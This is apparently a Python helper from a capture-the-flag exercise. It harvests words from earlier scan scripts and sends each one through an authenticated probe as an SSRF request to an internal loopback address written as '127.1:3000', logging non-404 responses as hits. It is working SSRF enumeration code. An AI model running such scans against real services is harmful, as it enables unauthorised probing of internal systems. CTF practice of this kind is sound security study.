import sys,re,time,glob,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
files=["ssrf_edge_scan.py","ssrf_edge_scan2.py","ssrf_edge_scan3.py","wave2_edge.py","wave3_edge.py","edge_rooms.py","gap_scan.py","fresh_rerun.py","combo_batch.py","thematic_batch2.py","param_scan.py"]
words=set()
pat=re.compile(r'"([a-z0-9][a-z0-9_\-]{1,45})"')
for f in files:
    try: s=open(f).read()
    except Exception: continue
    for m in pat.findall(s):
        if m.startswith(("http","api","the-room-where","where-")) and False: pass
        words.add(m)
# remove obvious non-path tokens
drop={"true","false","none","get","post","content","application","json","cookie","ct_session","admin_token","threading","default","https","http","utf-8","status","message","error","set-cookie","x-release","text","html","body"}
words={w for w in words if w not in drop and not w.startswith("x-")}
print("unique words",len(words),flush=True)
def is404(b):
    return '"status":404' in b and "404 Not Found" in b
hits=0
for i,w in enumerate(sorted(words)):
    st,b=probe("http://127.1:3000/"+w, OP)
    if st!=-1 and not is404(b):
        print("SSRF PLAIN HIT",w,"outer",st,b[:250].replace("\n"," "),flush=True); hits+=1
    time.sleep(0.42)
    if i%100==0: print("progress",i,flush=True)
print("DONE hits",hits)
